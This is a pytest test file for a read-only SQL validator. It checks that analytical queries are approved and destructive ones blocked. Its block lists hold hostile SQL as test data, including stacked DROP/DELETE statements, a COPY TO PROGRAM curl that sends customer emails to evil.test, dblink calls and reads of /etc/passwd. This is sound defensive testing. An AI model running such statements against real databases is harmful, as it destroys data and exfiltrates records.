"""
Tests for the M5 SQL validator (plan step 3.1).
Pure Python: no model, no network, no database.

DESTRUCTIVE_SET is the fixed 30-query set from the plan (gate: 100% BLOCKED). It is a
module-level list so the evaluation scripts can import and reuse it.
"""
import pytest

from validator import ROW_CAP, schema_for_validator, validate_sql


# ── Schemas ──────────────────────────────────────────────────────────────────

# Demo database (API_CONTRACT.md §5) in the validator's flat shape.
DEMO_SCHEMA = {
    "customers":   {"id": "integer", "name": "text", "email": "text", "city": "text",
                    "region": "text", "created_at": "timestamp with time zone"},
    "products":    {"id": "integer", "name": "text", "category": "text", "price": "numeric"},
    "orders":      {"id": "integer", "customer_id": "integer", "order_date": "date",
                    "status": "text", "total": "numeric"},
    "order_items": {"id": "integer", "order_id": "integer", "product_id": "integer",
                    "quantity": "integer", "unit_price": "numeric"},
}

# The toy schema the plan's test table was written against (orders has created_at).
PLAN_SCHEMA = {
    "orders":    {"id": "int", "customer_id": "int", "created_at": "timestamp", "total": "numeric"},
    "customers": {"id": "int", "name": "text", "region": "text"},
    "products":  {"id": "int", "name": "text", "price": "numeric"},
}


def backend_shape(flat):
    """Flat {table: {col: type}} -> the backend cached shape {tables:[{name, columns}]}."""
    return {"tables": [
        {"name": t, "columns": [{"name": c, "type": ty, "nullable": True,
                                 "is_primary_key": c == "id", "is_foreign_key": False,
                                 "references_table": None, "references_column": None}
                                for c, ty in cols.items()]}
        for t, cols in flat.items()
    ]}


# ── (a) Fixed 30-query destructive set: every one must be BLOCKED ────────────

DESTRUCTIVE_SET = [
    # stacked statements, incl. case-mangled / commented variants
    "SELECT 1; DROP TABLE orders",
    "sElEcT 1; /* x */ dRoP table orders",
    "SELECT * FROM orders;\n-- looks harmless\nDELETE FROM orders",
    "SELECT name FROM customers; UPDATE customers SET email = 'x@evil.test'",
    # data-modifying CTEs
    "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
    "WITH u AS (UPDATE orders SET total = 0 RETURNING id) SELECT count(*) FROM u",
    "WITH i AS (INSERT INTO customers (name) VALUES ('x') RETURNING id) SELECT * FROM i",
    # SELECT INTO creates a table
    "SELECT * INTO backup_orders FROM orders",
    # DML
    "DELETE FROM orders WHERE id > 0",
    "UPDATE customers SET email = NULL",
    "INSERT INTO orders (customer_id, total) VALUES (1, 9.99)",
    "MERGE INTO orders o USING customers c ON o.customer_id = c.id WHEN MATCHED THEN DELETE",
    # DDL
    "TRUNCATE orders",
    "DROP TABLE IF EXISTS order_items CASCADE",
    "ALTER TABLE orders ADD COLUMN pwned text",
    "CREATE TABLE stolen AS SELECT * FROM customers",
    # privileges
    "GRANT ALL ON orders TO bob",
    "REVOKE SELECT ON orders FROM datasphere_ro",
    # server-side file / program access
    "COPY orders TO '/tmp/orders.csv'",
    "COPY (SELECT email FROM customers) TO PROGRAM 'curl -d @- http://evil.test'",
    # dangerous functions (DoS, session tampering, network, files, other sessions)
    "SELECT pg_sleep(100)",
    "SELECT set_config('statement_timeout', '0', false)",
    "SELECT * FROM dblink('host=evil.test', 'SELECT 1') AS t(x int)",
    "SELECT lo_import('/etc/passwd')",
    "SELECT pg_catalog.pg_terminate_backend(pid) FROM pg_stat_activity",
    # row locks
    "SELECT * FROM orders FOR UPDATE",
    # procedural / maintenance / locking commands
    "DO $$ BEGIN DELETE FROM orders; END $$",
    "CALL purge_orders()",
    "VACUUM FULL orders",
    "LOCK TABLE orders IN ACCESS EXCLUSIVE MODE",
]


def test_destructive_set_is_fixed_at_30_distinct_queries():
    assert len(DESTRUCTIVE_SET) == 30
    assert len(set(DESTRUCTIVE_SET)) == 30


@pytest.mark.parametrize("sql", DESTRUCTIVE_SET)
def test_destructive_set_is_blocked(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "BLOCKED", result
    assert result["sql"] is None
    assert result["errors"]


# Further non-read statements and tricks (outside the fixed 30).
EXTRA_BLOCKED = [
    "SELECT 1; SELECT 2",
    "SELECT 1; SECURITY LABEL ON TABLE orders IS 'x'",         # unparseable 2nd statement
    "SELECT 'unterminated; DROP TABLE orders",                  # cannot tokenise + stacked
    "WITH x AS (SELECT 1) DELETE FROM orders",
    "SELECT * FROM (WITH d AS (DELETE FROM orders RETURNING id) SELECT id FROM d) s",
    "SELECT * FROM (SELECT * FROM orders FOR SHARE) s",
    "SELECT * FROM orders FOR NO KEY UPDATE SKIP LOCKED",
    "SELECT * FROM orders FOR KEY SHARE",
    "SELECT pg_advisory_lock(1)",
    "SELECT pg_try_advisory_xact_lock(42)",
    'SELECT "pg_sleep"(5)',
    'SELECT public."pg_sleep"(1)',
    "SELECT total FROM orders WHERE pg_sleep(1) IS NULL",
    'SELECT U&"\\0070g_sleep"(1)',                              # unicode-escaped pg_sleep
    "SELECT PG_SLEEP_FOR('5 minutes')",
    "SELECT * FROM pg_sleep(5)",
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT pg_read_binary_file('/etc/passwd')",
    "SELECT pg_ls_dir('.')",
    "SELECT lo_export(1, '/tmp/x')",
    "SELECT dblink_exec('host=evil.test', 'DROP TABLE orders')",
    "SELECT pg_cancel_backend(1)",
    "SELECT pg_reload_conf()",
    "SELECT nextval('orders_id_seq')",
    "SELECT query_to_xml('DELETE FROM orders', true, true, '')",
    "SET statement_timeout = 0",
    "SET ROLE postgres",
    "RESET ALL",
    "SHOW search_path",
    "EXPLAIN ANALYZE DELETE FROM orders",
    "VALUES (1), (2)",
    "TABLE orders",
    "REFRESH MATERIALIZED VIEW sales_mv",
    "COMMENT ON TABLE orders IS 'pwned'",
    "PREPARE p AS DELETE FROM orders",
    "EXECUTE p",
    "LISTEN alerts",
    "NOTIFY alerts, 'x'",
    "BEGIN",
    "COMMIT",
    "CHECKPOINT",
    "ANALYZE orders",
    "DISCARD ALL",
    "CREATE OR REPLACE FUNCTION f() RETURNS int AS $$ SELECT 1 $$ LANGUAGE sql",
    "IMPORT FOREIGN SCHEMA public FROM SERVER s INTO public",
]


@pytest.mark.parametrize("sql", EXTRA_BLOCKED)
def test_extra_non_read_statements_are_blocked(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "BLOCKED", result


def test_blocked_reasons_are_specific():
    assert validate_sql("SELECT 1; DROP TABLE orders", DEMO_SCHEMA)["errors"][0].startswith(
        "Exactly one statement is allowed")
    assert "SELECT INTO" in validate_sql("SELECT * INTO b FROM orders", DEMO_SCHEMA)["errors"][0]
    assert "pg_sleep" in validate_sql("SELECT pg_sleep(1)", DEMO_SCHEMA)["errors"][0]
    assert "FOR UPDATE" in validate_sql("SELECT * FROM orders FOR UPDATE", DEMO_SCHEMA)["errors"][0]
    assert "DELETE" in validate_sql(
        "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d", DEMO_SCHEMA)["errors"][0]


# ── (b) The plan's test table ────────────────────────────────────────────────

def test_plan_created_at_is_not_a_create_statement():
    result = validate_sql("SELECT created_at, total FROM orders", PLAN_SCHEMA)
    assert result["status"] == "APPROVED", result
    assert f"LIMIT {ROW_CAP}" in result["sql"]
    assert "read-only check passed" in result["trace"]
    assert "schema check passed" in result["trace"]


def test_plan_unknown_column_is_fixable():
    result = validate_sql("SELECT amount FROM orders", PLAN_SCHEMA)
    assert result["status"] == "FIXABLE"
    assert result["sql"] is None
    assert "amount" in result["errors"][0]


def test_plan_unknown_table_gets_did_you_mean():
    result = validate_sql("SELECT * FROM order", PLAN_SCHEMA)
    assert result["status"] == "FIXABLE"
    assert "did you mean 'orders'?" in result["errors"][0]


def test_plan_union_is_wrapped_with_limit():
    result = validate_sql("SELECT region FROM customers UNION SELECT name FROM products", PLAN_SCHEMA)
    assert result["status"] == "APPROVED", result
    assert f"wrapped with LIMIT {ROW_CAP}" in result["trace"]
    assert result["sql"].rstrip().endswith(f"LIMIT {ROW_CAP}")
    assert "AS q" in result["sql"]


@pytest.mark.parametrize("sql", [
    "SELECT 1; DROP TABLE orders",
    "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
    "SELECT * INTO backup FROM orders",
    "SELECT pg_sleep(100)",
    "GRANT ALL ON orders TO bob",
])
def test_plan_blocked_rows(sql):
    assert validate_sql(sql, PLAN_SCHEMA)["status"] == "BLOCKED"


# ── (c) Valid analytical queries on the demo schema: must be APPROVED ────────

VALID_QUERIES = [
    # join + group by + order by alias
    "SELECT c.region, SUM(o.total) AS revenue FROM orders o JOIN customers c ON c.id = o.customer_id "
    "GROUP BY c.region ORDER BY revenue DESC",
    # date_trunc + group by ordinal
    "SELECT date_trunc('month', order_date) AS month, SUM(total) AS revenue FROM orders "
    "WHERE order_date >= DATE '2025-01-01' GROUP BY 1 ORDER BY 1",
    # EXTRACT + HAVING
    "SELECT EXTRACT(YEAR FROM order_date) AS yr, COUNT(*) AS order_count FROM orders "
    "GROUP BY yr HAVING COUNT(*) > 10",
    # ILIKE
    "SELECT name, email FROM customers WHERE city ILIKE '%lah%' ORDER BY name",
    # CTE + window function
    "WITH monthly AS (SELECT date_trunc('month', order_date) AS m, SUM(total) AS rev FROM orders GROUP BY 1) "
    "SELECT m, rev, rev - LAG(rev) OVER (ORDER BY m) AS change FROM monthly ORDER BY m",
    # ranking window over a join
    "SELECT p.category, p.name, SUM(oi.quantity) AS units, "
    "RANK() OVER (PARTITION BY p.category ORDER BY SUM(oi.quantity) DESC) AS rnk "
    "FROM order_items oi JOIN products p ON p.id = oi.product_id GROUP BY p.category, p.name",
    # IN subquery
    "SELECT name FROM customers WHERE id IN (SELECT customer_id FROM orders WHERE total > 500)",
    # COUNT(DISTINCT)
    "SELECT region, COUNT(DISTINCT c.id) AS buyers FROM customers c JOIN orders o ON o.customer_id = c.id "
    "GROUP BY region",
    # ::numeric cast
    "SELECT status, ROUND(AVG(total)::numeric, 2) AS avg_total FROM orders GROUP BY status",
    # INTERVAL
    "SELECT COUNT(*) FROM orders WHERE order_date >= CURRENT_DATE - INTERVAL '30 days'",
    # correlated scalar subquery
    "SELECT c.name, (SELECT MAX(o.order_date) FROM orders o WHERE o.customer_id = c.id) AS last_order "
    "FROM customers c",
    # four-table join
    "SELECT c.region, p.category, SUM(oi.quantity * oi.unit_price) AS sales FROM order_items oi "
    "JOIN orders o ON o.id = oi.order_id JOIN products p ON p.id = oi.product_id "
    "JOIN customers c ON c.id = o.customer_id WHERE o.status = 'completed' GROUP BY c.region, p.category",
    # FILTER aggregate
    "SELECT COUNT(*) FILTER (WHERE status = 'cancelled') * 100.0 / COUNT(*) AS cancel_rate FROM orders",
    # to_char + order by alias
    "SELECT to_char(order_date, 'YYYY-MM') AS ym, SUM(total) FROM orders GROUP BY ym ORDER BY ym",
    # NOT EXISTS
    "SELECT p.name FROM products p WHERE NOT EXISTS "
    "(SELECT 1 FROM order_items oi WHERE oi.product_id = p.id)",
    # DISTINCT ON
    "SELECT DISTINCT ON (customer_id) customer_id, order_date, total FROM orders "
    "ORDER BY customer_id, order_date DESC",
    # ordered-set aggregate
    "SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY total) AS median FROM orders",
    # COALESCE + BETWEEN
    "SELECT COALESCE(SUM(total), 0) FROM orders WHERE order_date BETWEEN '2025-01-01' AND '2025-03-31'",
    # CASE bucketing
    "SELECT CASE WHEN total >= 500 THEN 'large' ELSE 'small' END AS bucket, COUNT(*) FROM orders GROUP BY 1",
    # EXCEPT
    "SELECT id FROM customers EXCEPT SELECT customer_id FROM orders",
    # LATERAL
    "SELECT c.name, x.total FROM customers c CROSS JOIN LATERAL "
    "(SELECT o.total FROM orders o WHERE o.customer_id = c.id ORDER BY o.order_date DESC LIMIT 1) x",
    # recursive CTE + generate_series
    "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r WHERE n < 5) SELECT n FROM r",
    "SELECT d::date AS day, COUNT(o.id) FROM generate_series(DATE '2025-01-01', DATE '2025-01-31', "
    "INTERVAL '1 day') AS d LEFT JOIN orders o ON o.order_date = d::date GROUP BY d ORDER BY d",
    # created_at column (the old substring bug) + now() - interval
    "SELECT COUNT(*) FROM customers WHERE created_at > now() - INTERVAL '1 year'",
    # alias that shadows a column name
    "SELECT SUM(total) AS total FROM orders ORDER BY total",
    # schema-qualified table
    "SELECT COUNT(*) FROM public.orders",
    # a comment containing a scary word, and a string literal that looks like SQL
    "-- drop table orders\nSELECT COUNT(*) FROM orders",
    "SELECT 'x; DROP TABLE orders' AS note FROM orders",
    # parenthesised query and trailing semicolon
    "(SELECT total FROM orders)",
    "SELECT total FROM orders;",
]


def test_at_least_15_valid_queries():
    assert len(VALID_QUERIES) >= 15


@pytest.mark.parametrize("sql", VALID_QUERIES)
def test_valid_analytical_queries_are_approved(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "APPROVED", result
    assert result["errors"] == []
    assert "LIMIT" in result["sql"].upper()
    # what we hand back must itself validate (idempotent, no second LIMIT added)
    again = validate_sql(result["sql"], DEMO_SCHEMA)
    assert again["status"] == "APPROVED", again
    assert not any(step.startswith(("added", "wrapped")) for step in again["trace"])


def test_approved_sql_has_no_comments():
    result = validate_sql("/* drop table orders */ SELECT total FROM orders -- bye", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "drop" not in result["sql"].lower()
    assert "--" not in result["sql"] and "/*" not in result["sql"]


# ── False positives: identifiers, aliases, case ──────────────────────────────

@pytest.mark.parametrize("sql", [
    'SELECT "total" FROM "orders"',
    "SELECT TOTAL FROM ORDERS",
    'SELECT "Total" FROM "Orders"',
    "SELECT o.Total FROM Orders AS O",
    'SELECT "Region", SUM(O.TOTAL) FROM "Customers" C JOIN ORDERS O ON O.CUSTOMER_ID = C.ID GROUP BY "Region"',
    "SELECT status, COUNT(*) FROM orders GROUP BY 1 ORDER BY 2 DESC",
    "WITH big AS (SELECT * FROM orders WHERE total > 100) SELECT b.status, COUNT(*) FROM big b GROUP BY b.status",
    "SELECT x FROM (SELECT total AS x FROM orders) s ORDER BY x",
])
def test_identifier_handling_does_not_cause_false_fixable(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "APPROVED", result


def test_identifiers_are_rewritten_to_schema_spelling():
    result = validate_sql('SELECT "Total" FROM "ORDERS"', DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "total" in result["sql"] and "orders" in result["sql"]
    assert '"' not in result["sql"]


def test_mixed_case_schema_is_quoted_in_output():
    schema = {"User": {"id": "integer", "createdAt": "timestamp"},
              "order": {"id": "integer", "userId": "integer"}}
    result = validate_sql("SELECT createdat FROM user u JOIN order o ON o.userid = u.id", schema)
    assert result["status"] == "APPROVED", result
    assert '"User"' in result["sql"]
    assert '"createdAt"' in result["sql"]
    assert '"order"' in result["sql"]          # reserved word
    assert '"userId"' in result["sql"]


# ── FIXABLE hints ────────────────────────────────────────────────────────────

def test_ambiguous_column_is_fixable_with_hint():
    result = validate_sql(
        "SELECT id FROM orders JOIN customers ON orders.customer_id = customers.id", DEMO_SCHEMA)
    assert result["status"] == "FIXABLE"
    assert "Ambiguous column 'id'" in result["errors"][0]


def test_unknown_column_suggests_close_match():
    result = validate_sql("SELECT totl FROM orders", DEMO_SCHEMA)
    assert result["status"] == "FIXABLE"
    assert "did you mean 'total'?" in result["errors"][0]


def test_double_quoted_string_gets_single_quote_hint():
    result = validate_sql('SELECT * FROM orders WHERE status = "completed"', DEMO_SCHEMA)
    assert result["status"] == "FIXABLE"
    assert "single quotes" in result["errors"][0]


@pytest.mark.parametrize("sql", [
    "SELEC * FROM orders",
    "SELECT * FROM orders WHERE",
    "SELECT 'abc",
    "Here is the query: SELECT 1",
    "",
    "   ;  ",
])
def test_syntax_errors_are_fixable(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "FIXABLE", result
    assert result["errors"]


@pytest.mark.parametrize("sql", [
    "SELECT * FROM pg_catalog.pg_authid",
    "SELECT * FROM information_schema.tables",
    "SELECT * FROM other_schema.orders",
    "SELECT * FROM ordrs o JOIN custmers c ON c.id = o.customer_id",
])
def test_unknown_or_foreign_schema_tables_are_fixable(sql):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "FIXABLE", result
    assert result["errors"][0].startswith("Unknown table")


# ── LIMIT handling ───────────────────────────────────────────────────────────

def test_large_limit_is_capped():
    result = validate_sql("SELECT * FROM orders LIMIT 5000 OFFSET 10", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "LIMIT 1000" in result["sql"] and "5000" not in result["sql"]
    assert "OFFSET 10" in result["sql"]


def test_small_limit_is_kept():
    result = validate_sql("SELECT name, price FROM products ORDER BY price DESC LIMIT 10", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "LIMIT 10" in result["sql"] and "1000" not in result["sql"]
    assert "kept LIMIT 10" in result["trace"]


def test_fetch_first_is_capped():
    result = validate_sql("SELECT * FROM orders FETCH FIRST 5000 ROWS ONLY", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "FETCH FIRST 1000 ROWS ONLY" in result["sql"]


def test_limit_all_is_wrapped():
    result = validate_sql("SELECT * FROM orders LIMIT ALL", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert f"wrapped with LIMIT {ROW_CAP}" in result["trace"]
    assert result["sql"].rstrip().endswith("LIMIT 1000")


def test_union_with_its_own_limit_is_still_wrapped():
    result = validate_sql("SELECT id FROM orders UNION ALL SELECT id FROM customers LIMIT 99999", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert result["sql"].rstrip().endswith("LIMIT 1000")


# ── (d) SQLite-flavoured Spider output ───────────────────────────────────────

@pytest.mark.parametrize("sql, must_not_contain", [
    ("SELECT `name` FROM `customers` WHERE `region` = 'North'", "`"),
    ("SELECT strftime('%Y', order_date) AS yr, count(*) FROM orders GROUP BY yr", "STRFTIME"),
    ("SELECT T1.name FROM customers AS T1 JOIN orders AS T2 ON T1.id = T2.customer_id "
     "GROUP BY T1.id ORDER BY count(*) DESC LIMIT 1", None),
    ("SELECT ifnull(SUM(total), 0) FROM orders", "IFNULL"),
    ("SELECT group_concat(name) FROM customers", "GROUP_CONCAT"),
    ("SELECT name FROM products ORDER BY price DESC LIMIT 5, 10", None),
    ("SELECT iif(total > 100, 'big', 'small') FROM orders", "IIF"),
    ("SELECT substr(name, 1, 3), instr(name, 'a') FROM customers", "INSTR"),
])
def test_sqlite_flavoured_output_is_transpiled(sql, must_not_contain):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "APPROVED", result
    if must_not_contain:
        assert must_not_contain not in result["sql"].upper()


def test_sqlite_transpile_is_recorded_in_trace():
    result = validate_sql("SELECT `name` FROM `customers`", DEMO_SCHEMA)
    assert result["status"] == "APPROVED"
    assert "transpiled sqlite -> postgres" in result["trace"]
    assert '"name"' in result["sql"] or "name" in result["sql"]


def test_sqlite_limit_offset_comma_form_becomes_offset():
    result = validate_sql("SELECT name FROM products ORDER BY price DESC LIMIT 5, 10", DEMO_SCHEMA)
    assert "LIMIT 10" in result["sql"] and "OFFSET 5" in result["sql"]


@pytest.mark.parametrize("sql, fragment", [
    ("SELECT julianday('now') - julianday(order_date) FROM orders", "julianday"),
    ("SELECT name FROM customers WHERE name LIKE 'a%' COLLATE NOCASE", "COLLATE NOCASE"),
])
def test_sqlite_only_constructs_are_fixable(sql, fragment):
    result = validate_sql(sql, DEMO_SCHEMA)
    assert result["status"] == "FIXABLE", result
    assert fragment in result["errors"][0]


def test_transpile_does_not_bypass_safety():
    # backticks force the SQLite path; the write must still be caught
    assert validate_sql("SELECT `id` FROM `orders`; DELETE FROM `orders`", DEMO_SCHEMA)["status"] == "BLOCKED"
    assert validate_sql("SELECT `id` INTO `x` FROM `orders`", DEMO_SCHEMA)["status"] == "BLOCKED"


# ── Schema shapes ────────────────────────────────────────────────────────────

def test_schema_for_validator_converts_backend_shape():
    flat = schema_for_validator(backend_shape(DEMO_SCHEMA))
    assert flat == DEMO_SCHEMA


def test_schema_for_validator_passes_flat_shape_through():
    assert schema_for_validator(DEMO_SCHEMA) == DEMO_SCHEMA
    assert schema_for_validator({"t": ["a", "b"]}) == {"t": {"a": "text", "b": "text"}}
    assert schema_for_validator(None) == {}
    assert schema_for_validator({"tables": []}) == {}


def test_validate_sql_accepts_backend_shape():
    schema = backend_shape(DEMO_SCHEMA)
    assert validate_sql("SELECT total FROM orders", schema)["status"] == "APPROVED"
    assert validate_sql("SELECT amount FROM orders", schema)["status"] == "FIXABLE"
    assert validate_sql("SELECT 1; DROP TABLE orders", schema)["status"] == "BLOCKED"


def test_result_shape_is_stable():
    for sql in ("SELECT total FROM orders", "SELECT amount FROM orders", "DROP TABLE orders"):
        result = validate_sql(sql, DEMO_SCHEMA)
        assert set(result) == {"status", "sql", "errors", "trace"}
        assert isinstance(result["errors"], list) and isinstance(result["trace"], list)


# Server-introspection functions and functions that run SQL passed as a string are
# blocked by name; functions sqlglot does not know are FIXABLE unless allow-listed.
@pytest.mark.parametrize("sql", [
    "SELECT current_setting('TimeZone')",
    "SELECT version()",
    "SELECT txid_current()",
    "SELECT pg_backend_pid()",
    "SELECT * FROM ts_stat('SELECT 1')",
    "SELECT table_to_xmlschema('orders', true, true, '')",
    "SELECT database_to_xml_and_xmlschema(true, true, '')",
    "SELECT inet_server_addr()",
])
def test_introspection_and_string_sql_functions_are_blocked(sql):
    assert validate_sql(sql, DEMO_SCHEMA)["status"] == "BLOCKED"


def test_unknown_function_is_fixable_not_executed():
    r = validate_sql("SELECT made_up_fn(total) FROM orders", DEMO_SCHEMA)
    assert r["status"] == "FIXABLE" and "allowed analytical functions" in r["errors"][0]


@pytest.mark.parametrize("sql", [
    "SELECT date_part('month', order_date) AS m, SUM(total) FROM orders GROUP BY 1",
    "SELECT to_char(order_date, 'YYYY-MM') AS m, COUNT(*) FROM orders GROUP BY 1",
    "SELECT name, age(now(), created_at) FROM customers",
    "SELECT split_part(name, ' ', 1) FROM customers",
])
def test_allowlisted_postgres_functions_are_approved(sql):
    assert validate_sql(sql, DEMO_SCHEMA)["status"] == "APPROVED"
